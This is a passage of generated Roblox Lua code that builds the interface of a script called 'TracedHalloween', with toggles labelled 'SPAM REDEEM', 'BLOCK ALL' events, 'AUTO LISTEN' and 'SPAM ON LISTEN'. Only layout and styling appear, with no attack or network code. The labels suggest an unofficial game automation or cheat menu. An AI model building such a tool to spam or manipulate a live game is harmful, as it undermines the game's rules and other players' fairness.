G.Frame_406.Size = UDim2.new(1, 0, 1, 0)
G.Frame_406.ZIndex = 4
G.Frame_406.Parent = G.TextButton_20

-- UICorner_286 (UICorner)
G.UICorner_286 = Instance.new("UICorner")
G.UICorner_286.CornerRadius = UDim.new(0, 6)
G.UICorner_286.Parent = G.Frame_406

-- Frame_407 (Frame)
G.Frame_407 = Instance.new("Frame")
G.Frame_407.BackgroundColor3 = Color3.fromRGB(19, 14, 23)
G.Frame_407.BackgroundTransparency = 0.10000000149011612
G.Frame_407.BorderSizePixel = 0
G.Frame_407.LayoutOrder = 12
G.Frame_407.Size = UDim2.new(1, 0, 0, 31)
G.Frame_407.Parent = G.Frame_368

-- UICorner_287 (UICorner)
G.UICorner_287 = Instance.new("UICorner")
G.UICorner_287.Parent = G.Frame_407

-- UIStroke_25 (UIStroke)
G.UIStroke_25 = Instance.new("UIStroke")
G.UIStroke_25.Color = Color3.fromRGB(48, 36, 54)
G.UIStroke_25.Transparency = 0.30000001192092896
G.UIStroke_25.Parent = G.Frame_407

-- TextLabel_11 (TextLabel)
G.TextLabel_11 = Instance.new("TextLabel")
G.TextLabel_11.BackgroundTransparency = 1
G.TextLabel_11.Position = UDim2.new(0, 11, 0, 0)
G.TextLabel_11.Size = UDim2.new(1, -94, 1, 0)
G.TextLabel_11.FontFace = Font.new("rbxasset://fonts/families/GothamSSm.json", Enum.FontWeight.Bold, Enum.FontStyle.Normal)
G.TextLabel_11.Text = "SPAM REDEEM"
G.TextLabel_11.TextColor3 = Color3.fromRGB(150, 138, 152)
G.TextLabel_11.TextSize = 11
G.TextLabel_11.TextXAlignment = Enum.TextXAlignment.Left
G.TextLabel_11.Parent = G.Frame_407

-- TextButton_21 (TextButton)
G.TextButton_21 = Instance.new("TextButton")
G.TextButton_21.BackgroundColor3 = Color3.fromRGB(31, 23, 37)
G.TextButton_21.BorderSizePixel = 0
G.TextButton_21.Position = UDim2.new(1, -83, 0.5, -12)
G.TextButton_21.Size = UDim2.new(0, 70, 0, 24)
G.TextButton_21.AutoButtonColor = false
G.TextButton_21.FontFace = Font.new("rbxasset://fonts/families/GothamSSm.json", Enum.FontWeight.Bold, Enum.FontStyle.Normal)
G.TextButton_21.Text = "START"
G.TextButton_21.TextColor3 = Color3.fromRGB(234, 226, 214)
G.TextButton_21.TextSize = 11
G.TextButton_21.Parent = G.Frame_407

-- UICorner_288 (UICorner)
G.UICorner_288 = Instance.new("UICorner")
G.UICorner_288.Parent = G.TextButton_21

-- UIStroke_26 (UIStroke)
G.UIStroke_26 = Instance.new("UIStroke")
G.UIStroke_26.Color = Color3.fromRGB(48, 36, 54)
G.UIStroke_26.Transparency = 0.20000000298023224
G.UIStroke_26.Parent = G.TextButton_21

-- UIScale_30 (UIScale)
G.UIScale_30 = Instance.new("UIScale")
G.UIScale_30.Parent = G.TextButton_21

-- Frame_408 (Frame)
G.Frame_408 = Instance.new("Frame")
G.Frame_408.BackgroundColor3 = Color3.fromRGB(255, 255, 255)
G.Frame_408.BackgroundTransparency = 1
G.Frame_408.BorderSizePixel = 0
G.Frame_408.Size = UDim2.new(1, 0, 1, 0)
G.Frame_408.ZIndex = 4
G.Frame_408.Parent = G.TextButton_21

-- UICorner_289 (UICorner)
G.UICorner_289 = Instance.new("UICorner")
G.UICorner_289.Parent = G.Frame_408

-- Frame_409 (Frame)
G.Frame_409 = Instance.new("Frame")
G.Frame_409.BackgroundColor3 = Color3.fromRGB(48, 36, 54)
G.Frame_409.BorderSizePixel = 0
G.Frame_409.Position = UDim2.new(0, 9, 0.5, -3)
G.Frame_409.Size = UDim2.new(0, 7, 0, 7)
G.Frame_409.Parent = G.TextButton_21

-- UICorner_290 (UICorner)
G.UICorner_290 = Instance.new("UICorner")
G.UICorner_290.CornerRadius = UDim.new(0, 4)
G.UICorner_290.Parent = G.Frame_409

-- Frame_410 (Frame)
G.Frame_410 = Instance.new("Frame")
G.Frame_410.BackgroundColor3 = Color3.fromRGB(19, 14, 23)
G.Frame_410.BackgroundTransparency = 0.10000000149011612
G.Frame_410.BorderSizePixel = 0
G.Frame_410.LayoutOrder = 13
G.Frame_410.Size = UDim2.new(1, 0, 0, 31)
G.Frame_410.Parent = G.Frame_368

-- UICorner_291 (UICorner)
G.UICorner_291 = Instance.new("UICorner")
G.UICorner_291.Parent = G.Frame_410

-- UIStroke_27 (UIStroke)
G.UIStroke_27 = Instance.new("UIStroke")
G.UIStroke_27.Color = Color3.fromRGB(48, 36, 54)
G.UIStroke_27.Transparency = 0.30000001192092896
G.UIStroke_27.Parent = G.Frame_410

-- TextLabel_12 (TextLabel)
G.TextLabel_12 = Instance.new("TextLabel")
G.TextLabel_12.BackgroundTransparency = 1
G.TextLabel_12.Position = UDim2.new(0, 11, 0, 0)
G.TextLabel_12.Size = UDim2.new(0, 56, 0, 31)
G.TextLabel_12.FontFace = Font.new("rbxasset://fonts/families/GothamSSm.json", Enum.FontWeight.Bold, Enum.FontStyle.Normal)
G.TextLabel_12.Text = "SPEED"
G.TextLabel_12.TextColor3 = Color3.fromRGB(150, 138, 152)
G.TextLabel_12.TextSize = 11
G.TextLabel_12.TextXAlignment = Enum.TextXAlignment.Left
G.TextLabel_12.Parent = G.Frame_410

-- Frame_411 (Frame)
G.Frame_411 = Instance.new("Frame")
G.Frame_411.BackgroundColor3 = Color3.fromRGB(11, 8, 14)
G.Frame_411.BorderSizePixel = 0
G.Frame_411.Position = UDim2.new(1, -177, 0.5, -11)
G.Frame_411.Size = UDim2.new(0, 168, 0, 23)
G.Frame_411.Parent = G.Frame_410

-- UICorner_292 (UICorner)
G.UICorner_292 = Instance.new("UICorner")
G.UICorner_292.CornerRadius = UDim.new(0, 7)
G.UICorner_292.Parent = G.Frame_411

-- TextButton_22 (TextButton)
G.TextButton_22 = Instance.new("TextButton")
G.TextButton_22.BackgroundColor3 = Color3.fromRGB(214, 104, 36)
G.TextButton_22.BorderSizePixel = 0
G.TextButton_22.Position = UDim2.new(0, 1, 0, 1)
G.TextButton_22.Size = UDim2.new(0.5, -2, 1, -2)
G.TextButton_22.AutoButtonColor = false
G.TextButton_22.FontFace = Font.new("rbxasset://fonts/families/GothamSSm.json", Enum.FontWeight.Bold, Enum.FontStyle.Normal)
G.TextButton_22.Text = "MAX"
G.TextButton_22.TextColor3 = Color3.fromRGB(30, 12, 4)
G.TextButton_22.TextSize = 10
G.TextButton_22.Parent = G.Frame_411

-- UICorner_293 (UICorner)
G.UICorner_293 = Instance.new("UICorner")
G.UICorner_293.CornerRadius = UDim.new(0, 6)
G.UICorner_293.Parent = G.TextButton_22

-- UIScale_31 (UIScale)
G.UIScale_31 = Instance.new("UIScale")
G.UIScale_31.Parent = G.TextButton_22

-- Frame_412 (Frame)
G.Frame_412 = Instance.new("Frame")
G.Frame_412.BackgroundColor3 = Color3.fromRGB(255, 255, 255)
G.Frame_412.BackgroundTransparency = 1
G.Frame_412.BorderSizePixel = 0
G.Frame_412.Size = UDim2.new(1, 0, 1, 0)
G.Frame_412.ZIndex = 4
G.Frame_412.Parent = G.TextButton_22

-- UICorner_294 (UICorner)
G.UICorner_294 = Instance.new("UICorner")
G.UICorner_294.CornerRadius = UDim.new(0, 6)
G.UICorner_294.Parent = G.Frame_412

-- TextButton_23 (TextButton)
G.TextButton_23 = Instance.new("TextButton")
G.TextButton_23.BackgroundColor3 = Color3.fromRGB(11, 8, 14)
G.TextButton_23.BorderSizePixel = 0
G.TextButton_23.Position = UDim2.new(0.5, 1, 0, 1)
G.TextButton_23.Size = UDim2.new(0.5, -2, 1, -2)
G.TextButton_23.AutoButtonColor = false
G.TextButton_23.FontFace = Font.new("rbxasset://fonts/families/GothamSSm.json", Enum.FontWeight.Bold, Enum.FontStyle.Normal)
G.TextButton_23.Text = "EVERY\nWORD"
G.TextButton_23.TextColor3 = Color3.fromRGB(150, 138, 152)
G.TextButton_23.Parent = G.Frame_411

-- UICorner_295 (UICorner)
G.UICorner_295 = Instance.new("UICorner")
G.UICorner_295.CornerRadius = UDim.new(0, 6)
G.UICorner_295.Parent = G.TextButton_23

-- UIScale_32 (UIScale)
G.UIScale_32 = Instance.new("UIScale")
G.UIScale_32.Parent = G.TextButton_23

-- Frame_413 (Frame)
G.Frame_413 = Instance.new("Frame")
G.Frame_413.BackgroundColor3 = Color3.fromRGB(255, 255, 255)
G.Frame_413.BackgroundTransparency = 1
G.Frame_413.BorderSizePixel = 0
G.Frame_413.Size = UDim2.new(1, 0, 1, 0)
G.Frame_413.ZIndex = 4
G.Frame_413.Parent = G.TextButton_23

-- UICorner_296 (UICorner)
G.UICorner_296 = Instance.new("UICorner")
G.UICorner_296.CornerRadius = UDim.new(0, 6)
G.UICorner_296.Parent = G.Frame_413

-- TextLabel_13 (TextLabel)
G.TextLabel_13 = Instance.new("TextLabel")
G.TextLabel_13.AnchorPoint = Vector2.new(0.5, 1)
G.TextLabel_13.BackgroundTransparency = 1
G.TextLabel_13.Position = UDim2.new(0.5, 0, 0, -1)
G.TextLabel_13.Size = UDim2.new(0, 64, 0, 8)
G.TextLabel_13.ZIndex = 3
G.TextLabel_13.FontFace = Font.new("rbxasset://fonts/families/GothamSSm.json", Enum.FontWeight.Heavy, Enum.FontStyle.Normal)
G.TextLabel_13.Text = "RECOMMENDED"
G.TextLabel_13.TextColor3 = Color3.fromRGB(222, 176, 86)
G.TextLabel_13.TextTransparency = 0.34999999403953552
G.TextLabel_13.Parent = G.TextButton_23

-- Frame_414 (Frame)
G.Frame_414 = Instance.new("Frame")
G.Frame_414.BackgroundColor3 = Color3.fromRGB(19, 14, 23)
G.Frame_414.BackgroundTransparency = 0.10000000149011612
G.Frame_414.BorderSizePixel = 0
G.Frame_414.LayoutOrder = 14
G.Frame_414.Size = UDim2.new(1, 0, 0, 31)
G.Frame_414.Parent = G.Frame_368

-- UICorner_297 (UICorner)
G.UICorner_297 = Instance.new("UICorner")
G.UICorner_297.Parent = G.Frame_414

-- UIStroke_28 (UIStroke)
G.UIStroke_28 = Instance.new("UIStroke")
G.UIStroke_28.Color = Color3.fromRGB(48, 36, 54)
G.UIStroke_28.Transparency = 0.30000001192092896
G.UIStroke_28.Parent = G.Frame_414

-- TextLabel_14 (TextLabel)
G.TextLabel_14 = Instance.new("TextLabel")
G.TextLabel_14.BackgroundTransparency = 1
G.TextLabel_14.Position = UDim2.new(0, 11, 0, 0)
G.TextLabel_14.Size = UDim2.new(1, -104, 1, 0)
G.TextLabel_14.FontFace = Font.new("rbxasset://fonts/families/GothamSSm.json", Enum.FontWeight.Bold, Enum.FontStyle.Normal)
G.TextLabel_14.Text = "EVENTS"
G.TextLabel_14.TextColor3 = Color3.fromRGB(150, 138, 152)
G.TextLabel_14.TextSize = 11
G.TextLabel_14.TextXAlignment = Enum.TextXAlignment.Left
G.TextLabel_14.Parent = G.Frame_414

-- TextButton_24 (TextButton)
G.TextButton_24 = Instance.new("TextButton")
G.TextButton_24.BackgroundColor3 = Color3.fromRGB(31, 23, 37)
G.TextButton_24.BorderSizePixel = 0
G.TextButton_24.Position = UDim2.new(1, -97, 0.5, -12)
G.TextButton_24.Size = UDim2.new(0, 84, 0, 24)
G.TextButton_24.AutoButtonColor = false
G.TextButton_24.FontFace = Font.new("rbxasset://fonts/families/GothamSSm.json", Enum.FontWeight.Bold, Enum.FontStyle.Normal)
G.TextButton_24.Text = "BLOCK ALL"
G.TextButton_24.TextColor3 = Color3.fromRGB(234, 226, 214)
G.TextButton_24.TextSize = 10
G.TextButton_24.Parent = G.Frame_414

-- UICorner_298 (UICorner)
G.UICorner_298 = Instance.new("UICorner")
G.UICorner_298.Parent = G.TextButton_24

-- UIStroke_29 (UIStroke)
G.UIStroke_29 = Instance.new("UIStroke")
G.UIStroke_29.Color = Color3.fromRGB(48, 36, 54)
G.UIStroke_29.Transparency = 0.20000000298023224
G.UIStroke_29.Parent = G.TextButton_24

-- UIScale_33 (UIScale)
G.UIScale_33 = Instance.new("UIScale")
G.UIScale_33.Parent = G.TextButton_24

-- Frame_415 (Frame)
G.Frame_415 = Instance.new("Frame")
G.Frame_415.BackgroundColor3 = Color3.fromRGB(255, 255, 255)
G.Frame_415.BackgroundTransparency = 1
G.Frame_415.BorderSizePixel = 0
G.Frame_415.Size = UDim2.new(1, 0, 1, 0)
G.Frame_415.ZIndex = 4
G.Frame_415.Parent = G.TextButton_24

-- UICorner_299 (UICorner)
G.UICorner_299 = Instance.new("UICorner")
G.UICorner_299.Parent = G.Frame_415

-- Settings (Frame)
G.Settings = Instance.new("Frame")
G.Settings.Name = "Settings"
G.Settings.Active = true
G.Settings.BackgroundColor3 = Color3.fromRGB(255, 255, 255)
G.Settings.BorderSizePixel = 0
G.Settings.ClipsDescendants = true
G.Settings.Size = UDim2.new(0, 300, 0, 244)
G.Settings.Visible = false
G.Settings.Parent = G.TracedHalloween

-- UICorner_300 (UICorner)
G.UICorner_300 = Instance.new("UICorner")
G.UICorner_300.CornerRadius = UDim.new(0, 14)
G.UICorner_300.Parent = G.Settings

-- UIGradient_7 (UIGradient)
G.UIGradient_7 = Instance.new("UIGradient")
G.UIGradient_7.Color = ColorSequence.new({ColorSequenceKeypoint.new(0, Color3.fromRGB(20, 12, 30)), ColorSequenceKeypoint.new(0.69999998807907104, Color3.fromRGB(8, 6, 11)), ColorSequenceKeypoint.new(1, Color3.fromRGB(13, 9, 18))})
G.UIGradient_7.Rotation = 90
G.UIGradient_7.Parent = G.Settings

-- UIStroke_30 (UIStroke)
G.UIStroke_30 = Instance.new("UIStroke")
G.UIStroke_30.Color = Color3.fromRGB(214, 104, 36)
G.UIStroke_30.Thickness = 1.5
G.UIStroke_30.Transparency = 0.44999998807907104
G.UIStroke_30.Parent = G.Settings

-- Pop_2 (UIScale)
G.Pop_2 = Instance.new("UIScale")
G.Pop_2.Name = "Pop"
G.Pop_2.Parent = G.Settings

-- Frame_416 (Frame)
G.Frame_416 = Instance.new("Frame")
G.Frame_416.BackgroundColor3 = Color3.fromRGB(19, 14, 23)
G.Frame_416.BorderSizePixel = 0
G.Frame_416.Size = UDim2.new(1, 0, 0, 44)
G.Frame_416.Parent = G.Settings

-- UICorner_301 (UICorner)
G.UICorner_301 = Instance.new("UICorner")
G.UICorner_301.CornerRadius = UDim.new(0, 14)
G.UICorner_301.Parent = G.Frame_416

-- Frame_417 (Frame)
G.Frame_417 = Instance.new("Frame")
G.Frame_417.BackgroundColor3 = Color3.fromRGB(19, 14, 23)
G.Frame_417.BorderSizePixel = 0
G.Frame_417.Position = UDim2.new(0, 0, 1, -14)
G.Frame_417.Size = UDim2.new(1, 0, 0, 14)
G.Frame_417.Parent = G.Frame_416

-- Frame_418 (Frame)
G.Frame_418 = Instance.new("Frame")
G.Frame_418.BackgroundColor3 = Color3.fromRGB(214, 104, 36)
G.Frame_418.BorderSizePixel = 0
G.Frame_418.Position = UDim2.new(0, 0, 1, -1)
G.Frame_418.Size = UDim2.new(1, 0, 0, 1)
G.Frame_418.ZIndex = 2
G.Frame_418.Parent = G.Frame_416

-- UIGradient_8 (UIGradient)
G.UIGradient_8 = Instance.new("UIGradient")
G.UIGradient_8.Transparency = NumberSequence.new({NumberSequenceKeypoint.new(0, 0.30000001192092896, 0), NumberSequenceKeypoint.new(1, 1, 0)})
G.UIGradient_8.Parent = G.Frame_418

-- Frame_419 (Frame)
G.Frame_419 = Instance.new("Frame")
G.Frame_419.BackgroundColor3 = Color3.fromRGB(236, 150, 84)
G.Frame_419.BorderSizePixel = 0
G.Frame_419.Position = UDim2.new(0, -70, 1, -1)
G.Frame_419.Size = UDim2.new(0, 70, 0, 1)
G.Frame_419.ZIndex = 3
G.Frame_419.Parent = G.Frame_416

-- UIGradient_9 (UIGradient)
G.UIGradient_9 = Instance.new("UIGradient")
G.UIGradient_9.Transparency = NumberSequence.new({NumberSequenceKeypoint.new(0, 1, 0), NumberSequenceKeypoint.new(0.5, 0.15000000596046448, 0), NumberSequenceKeypoint.new(1, 1, 0)})
G.UIGradient_9.Parent = G.Frame_419

-- ImageLabel_2 (ImageLabel)
G.ImageLabel_2 = Instance.new("ImageLabel")
G.ImageLabel_2.BackgroundColor3 = Color3.fromRGB(31, 23, 37)
G.ImageLabel_2.BorderSizePixel = 0
G.ImageLabel_2.Position = UDim2.new(0, 12, 0.5, -12)
G.ImageLabel_2.Size = UDim2.new(0, 24, 0, 24)
G.ImageLabel_2.Image = "rbxthumb://type=Asset&id=129730513254619&w=150&h=150"
G.ImageLabel_2.ScaleType = Enum.ScaleType.Crop
G.ImageLabel_2.Parent = G.Frame_416

-- UICorner_302 (UICorner)
G.UICorner_302 = Instance.new("UICorner")
G.UICorner_302.CornerRadius = UDim.new(0, 12)
G.UICorner_302.Parent = G.ImageLabel_2

-- UIStroke_31 (UIStroke)
G.UIStroke_31 = Instance.new("UIStroke")
G.UIStroke_31.Color = Color3.fromRGB(214, 104, 36)
G.UIStroke_31.Thickness = 1.5
G.UIStroke_31.Transparency = 0.20000000298023224
G.UIStroke_31.Parent = G.ImageLabel_2

-- TextLabel_15 (TextLabel)
G.TextLabel_15 = Instance.new("TextLabel")
G.TextLabel_15.BackgroundTransparency = 1
G.TextLabel_15.Position = UDim2.new(0, 44, 0, 0)
G.TextLabel_15.Size = UDim2.new(1, -132, 1, 0)
G.TextLabel_15.FontFace = Font.new("rbxasset://fonts/families/GothamSSm.json", Enum.FontWeight.Heavy, Enum.FontStyle.Normal)
G.TextLabel_15.Text = "SETTINGS"
G.TextLabel_15.TextColor3 = Color3.fromRGB(234, 226, 214)
G.TextLabel_15.TextSize = 15
G.TextLabel_15.TextXAlignment = Enum.TextXAlignment.Left
G.TextLabel_15.Parent = G.Frame_416

-- TextButton_25 (TextButton)
G.TextButton_25 = Instance.new("TextButton")
G.TextButton_25.BackgroundColor3 = Color3.fromRGB(31, 23, 37)
G.TextButton_25.BorderSizePixel = 0
G.TextButton_25.Position = UDim2.new(1, -28, 0.5, -11)
G.TextButton_25.Size = UDim2.new(0, 22, 0, 22)
G.TextButton_25.AutoButtonColor = false
G.TextButton_25.FontFace = Font.new("rbxasset://fonts/families/GothamSSm.json", Enum.FontWeight.Bold, Enum.FontStyle.Normal)
G.TextButton_25.Text = "X"
G.TextButton_25.TextColor3 = Color3.fromRGB(234, 226, 214)
G.TextButton_25.TextSize = 12
G.TextButton_25.Parent = G.Frame_416

-- UICorner_303 (UICorner)
G.UICorner_303 = Instance.new("UICorner")
G.UICorner_303.Parent = G.TextButton_25

-- UIStroke_32 (UIStroke)
G.UIStroke_32 = Instance.new("UIStroke")
G.UIStroke_32.Color = Color3.fromRGB(48, 36, 54)
G.UIStroke_32.Transparency = 0.20000000298023224
G.UIStroke_32.Parent = G.TextButton_25

-- UIScale_34 (UIScale)
G.UIScale_34 = Instance.new("UIScale")
G.UIScale_34.Parent = G.TextButton_25

-- Frame_420 (Frame)
G.Frame_420 = Instance.new("Frame")
G.Frame_420.BackgroundColor3 = Color3.fromRGB(255, 255, 255)
G.Frame_420.BackgroundTransparency = 1
G.Frame_420.BorderSizePixel = 0
G.Frame_420.Size = UDim2.new(1, 0, 1, 0)
G.Frame_420.ZIndex = 4
G.Frame_420.Parent = G.TextButton_25

-- UICorner_304 (UICorner)
G.UICorner_304 = Instance.new("UICorner")
G.UICorner_304.Parent = G.Frame_420

-- Frame_421 (Frame)
G.Frame_421 = Instance.new("Frame")
G.Frame_421.BackgroundTransparency = 1
G.Frame_421.BorderSizePixel = 0
G.Frame_421.Position = UDim2.new(0, 10, 0, 50)
G.Frame_421.Size = UDim2.new(1, -20, 1, -58)
G.Frame_421.Parent = G.Settings

-- UIListLayout_3 (UIListLayout)
G.UIListLayout_3 = Instance.new("UIListLayout")
G.UIListLayout_3.Padding = UDim.new(0, 5)
G.UIListLayout_3.SortOrder = Enum.SortOrder.LayoutOrder
G.UIListLayout_3.Parent = G.Frame_421

-- Frame_422 (Frame)
G.Frame_422 = Instance.new("Frame")
G.Frame_422.BackgroundColor3 = Color3.fromRGB(19, 14, 23)
G.Frame_422.BackgroundTransparency = 0.10000000149011612
G.Frame_422.BorderSizePixel = 0
G.Frame_422.LayoutOrder = 1
G.Frame_422.Size = UDim2.new(1, 0, 0, 31)
G.Frame_422.Parent = G.Frame_421

-- UICorner_305 (UICorner)
G.UICorner_305 = Instance.new("UICorner")
G.UICorner_305.Parent = G.Frame_422

-- UIStroke_33 (UIStroke)
G.UIStroke_33 = Instance.new("UIStroke")
G.UIStroke_33.Color = Color3.fromRGB(48, 36, 54)
G.UIStroke_33.Transparency = 0.30000001192092896
G.UIStroke_33.Parent = G.Frame_422

-- TextLabel_16 (TextLabel)
G.TextLabel_16 = Instance.new("TextLabel")
G.TextLabel_16.BackgroundTransparency = 1
G.TextLabel_16.Position = UDim2.new(0, 12, 0, 0)
G.TextLabel_16.Size = UDim2.new(1, -56, 1, 0)
G.TextLabel_16.FontFace = Font.new("rbxasset://fonts/families/GothamSSm.json", Enum.FontWeight.Bold, Enum.FontStyle.Normal)
G.TextLabel_16.Text = "AUTO LISTEN"
G.TextLabel_16.TextColor3 = Color3.fromRGB(234, 226, 214)
G.TextLabel_16.TextSize = 11
G.TextLabel_16.TextTruncate = Enum.TextTruncate.AtEnd
G.TextLabel_16.TextXAlignment = Enum.TextXAlignment.Left
G.TextLabel_16.Parent = G.Frame_422

-- Frame_423 (Frame)
G.Frame_423 = Instance.new("Frame")
G.Frame_423.BackgroundColor3 = Color3.fromRGB(214, 104, 36)
G.Frame_423.BorderSizePixel = 0
G.Frame_423.Position = UDim2.new(1, -46, 0.5, -9)
G.Frame_423.Size = UDim2.new(0, 36, 0, 18)
G.Frame_423.Parent = G.Frame_422

-- UICorner_306 (UICorner)
G.UICorner_306 = Instance.new("UICorner")
G.UICorner_306.CornerRadius = UDim.new(0, 9)
G.UICorner_306.Parent = G.Frame_423

-- Frame_424 (Frame)
G.Frame_424 = Instance.new("Frame")
G.Frame_424.BackgroundColor3 = Color3.fromRGB(234, 226, 214)
G.Frame_424.BorderSizePixel = 0
G.Frame_424.Position = UDim2.new(0, 20, 0.5, -7)
G.Frame_424.Size = UDim2.new(0, 14, 0, 14)
G.Frame_424.Parent = G.Frame_423

-- UICorner_307 (UICorner)
G.UICorner_307 = Instance.new("UICorner")
G.UICorner_307.CornerRadius = UDim.new(0, 7)
G.UICorner_307.Parent = G.Frame_424

-- TextButton_26 (TextButton)
G.TextButton_26 = Instance.new("TextButton")
G.TextButton_26.BackgroundTransparency = 1
G.TextButton_26.Size = UDim2.new(1, 0, 1, 0)
G.TextButton_26.Text = ""
G.TextButton_26.Parent = G.Frame_422

-- UIScale_35 (UIScale)
G.UIScale_35 = Instance.new("UIScale")
G.UIScale_35.Parent = G.Frame_422

-- Frame_425 (Frame)
G.Frame_425 = Instance.new("Frame")
G.Frame_425.BackgroundColor3 = Color3.fromRGB(255, 255, 255)
G.Frame_425.BackgroundTransparency = 1
G.Frame_425.BorderSizePixel = 0
G.Frame_425.Size = UDim2.new(1, 0, 1, 0)
G.Frame_425.ZIndex = 4
G.Frame_425.Parent = G.Frame_422

-- UICorner_308 (UICorner)
G.UICorner_308 = Instance.new("UICorner")
G.UICorner_308.Parent = G.Frame_425

-- Frame_426 (Frame)
G.Frame_426 = Instance.new("Frame")
G.Frame_426.BackgroundColor3 = Color3.fromRGB(19, 14, 23)
G.Frame_426.BackgroundTransparency = 0.10000000149011612
G.Frame_426.BorderSizePixel = 0
G.Frame_426.LayoutOrder = 2
G.Frame_426.Size = UDim2.new(1, 0, 0, 31)
G.Frame_426.Parent = G.Frame_421

-- UICorner_309 (UICorner)
G.UICorner_309 = Instance.new("UICorner")
G.UICorner_309.Parent = G.Frame_426

-- UIStroke_34 (UIStroke)
G.UIStroke_34 = Instance.new("UIStroke")
G.UIStroke_34.Color = Color3.fromRGB(48, 36, 54)
G.UIStroke_34.Transparency = 0.30000001192092896
G.UIStroke_34.Parent = G.Frame_426

-- TextLabel_17 (TextLabel)
G.TextLabel_17 = Instance.new("TextLabel")
G.TextLabel_17.BackgroundTransparency = 1
G.TextLabel_17.Position = UDim2.new(0, 12, 0, 0)
G.TextLabel_17.Size = UDim2.new(1, -56, 1, 0)
G.TextLabel_17.FontFace = Font.new("rbxasset://fonts/families/GothamSSm.json", Enum.FontWeight.Bold, Enum.FontStyle.Normal)
G.TextLabel_17.Text = "SPAM ON LISTEN"
G.TextLabel_17.TextColor3 = Color3.fromRGB(150, 138, 152)
G.TextLabel_17.TextSize = 11
G.TextLabel_17.TextTruncate = Enum.TextTruncate.AtEnd
G.TextLabel_17.TextXAlignment = Enum.TextXAlignment.Left
G.TextLabel_17.Parent = G.Frame_426

-- Frame_427 (Frame)
G.Frame_427 = Instance.new("Frame")
G.Frame_427.BackgroundColor3 = Color3.fromRGB(48, 36, 54)
G.Frame_427.BorderSizePixel = 0
G.Frame_427.Position = UDim2.new(1, -46, 0.5, -9)
G.Frame_427.Size = UDim2.new(0, 36, 0, 18)
G.Frame_427.Parent = G.Frame_426

-- UICorner_310 (UICorner)
G.UICorner_310 = Instance.new("UICorner")
G.UICorner_310.CornerRadius = UDim.new(0, 9)
G.UICorner_310.Parent = G.Frame_427

-- Frame_428 (Frame)
G.Frame_428 = Instance.new("Frame")
G.Frame_428.BackgroundColor3 = Color3.fromRGB(234, 226, 214)
G.Frame_428.BorderSizePixel = 0
G.Frame_428.Position = UDim2.new(0, 2, 0.5, -7)
G.Frame_428.Size = UDim2.new(0, 14, 0, 14)
G.Frame_428.Parent = G.Frame_427

-- UICorner_311 (UICorner)
G.UICorner_311 = Instance.new("UICorner")
G.UICorner_311.CornerRadius = UDim.new(0, 7)
G.UICorner_311.Parent = G.Frame_428

-- TextButton_27 (TextButton)
G.TextButton_27 = Instance.new("TextButton")
G.TextButton_27.BackgroundTransparency = 1
G.TextButton_27.Size = UDim2.new(1, 0, 1, 0)
G.TextButton_27.Text = ""
G.TextButton_27.Parent = G.Frame_426

-- UIScale_36 (UIScale)
G.UIScale_36 = Instance.new("UIScale")
G.UIScale_36.Parent = G.Frame_426

-- Frame_429 (Frame)
G.Frame_429 = Instance.new("Frame")
G.Frame_429.BackgroundColor3 = Color3.fromRGB(255, 255, 255)
G.Frame_429.BackgroundTransparency = 1
G.Frame_429.BorderSizePixel = 0
G.Frame_429.Size = UDim2.new(1, 0, 1, 0)
G.Frame_429.ZIndex = 4
G.Frame_429.Parent = G.Frame_426

-- UICorner_312 (UICorner)
G.UICorner_312 = Instance.new("UICorner")
G.UICorner_312.Parent = G.Frame_429

-- Frame_430 (Frame)
G.Frame_430 = Instance.new("Frame")
G.Frame_430.BackgroundColor3 = Color3.fromRGB(19, 14, 23)
G.Frame_430.BackgroundTransparency = 0.10000000149011612
G.Frame_430.BorderSizePixel = 0
G.Frame_430.LayoutOrder = 3
G.Frame_430.Size = UDim2.new(1, 0, 0, 31)
G.Frame_430.Parent = G.Frame_421

-- UICorner_313 (UICorner)
G.UICorner_313 = Instance.new("UICorner")
G.UICorner_313.Parent = G.Frame_430

-- UIStroke_35 (UIStroke)
G.UIStroke_35 = Instance.new("UIStroke")
G.UIStroke_35.Color = Color3.fromRGB(48, 36, 54)
G.UIStroke_35.Transparency = 0.30000001192092896
G.UIStroke_35.Parent = G.Frame_430

-- TextLabel_18 (TextLabel)
G.TextLabel_18 = Instance.new("TextLabel")
G.TextLabel_18.BackgroundTransparency = 1
G.TextLabel_18.Position = UDim2.new(0, 12, 0, 0)
G.TextLabel_18.Size = UDim2.new(1, -56, 1, 0)
G.TextLabel_18.FontFace = Font.new("rbxasset://fonts/families/GothamSSm.json", Enum.FontWeight.Bold, Enum.FontStyle.Normal)
G.TextLabel_18.Text = "SHOW KEYBINDS"
G.TextLabel_18.TextColor3 = Color3.fromRGB(234, 226, 214)
G.TextLabel_18.TextSize = 11
G.TextLabel_18.TextTruncate = Enum.TextTruncate.AtEnd
G.TextLabel_18.TextXAlignment = Enum.TextXAlignment.Left
G.TextLabel_18.Parent = G.Frame_430

-- Frame_431 (Frame)
G.Frame_431 = Instance.new("Frame")
G.Frame_431.BackgroundColor3 = Color3.fromRGB(214, 104, 36)
G.Frame_431.BorderSizePixel = 0
G.Frame_431.Position = UDim2.new(1, -46, 0.5, -9)
G.Frame_431.Size = UDim2.new(0, 36, 0, 18)
G.Frame_431.Parent = G.Frame_430

-- UICorner_314 (UICorner)
G.UICorner_314 = Instance.new("UICorner")
G.UICorner_314.CornerRadius = UDim.new(0, 9)
G.UICorner_314.Parent = G.Frame_431

-- Frame_432 (Frame)
G.Frame_432 = Instance.new("Frame")
G.Frame_432.BackgroundColor3 = Color3.fromRGB(234, 226, 214)
G.Frame_432.BorderSizePixel = 0
G.Frame_432.Position = UDim2.new(0, 20, 0.5, -7)
G.Frame_432.Size = UDim2.new(0, 14, 0, 14)
G.Frame_432.Parent = G.Frame_431

-- UICorner_315 (UICorner)
G.UICorner_315 = Instance.new("UICorner")
G.UICorner_315.CornerRadius = UDim.new(0, 7)
G.UICorner_315.Parent = G.Frame_432

-- TextButton_28 (TextButton)
G.TextButton_28 = Instance.new("TextButton")
G.TextButton_28.BackgroundTransparency = 1
G.TextButton_28.Size = UDim2.new(1, 0, 1, 0)
G.TextButton_28.Text = ""
G.TextButton_28.Parent = G.Frame_430

-- UIScale_37 (UIScale)
G.UIScale_37 = Instance.new("UIScale")
G.UIScale_37.Parent = G.Frame_430

-- Frame_433 (Frame)
G.Frame_433 = Instance.new("Frame")
G.Frame_433.BackgroundColor3 = Color3.fromRGB(255, 255, 255)
G.Frame_433.BackgroundTransparency = 1
G.Frame_433.BorderSizePixel = 0
G.Frame_433.Size = UDim2.new(1, 0, 1, 0)
G.Frame_433.ZIndex = 4
G.Frame_433.Parent = G.Frame_430

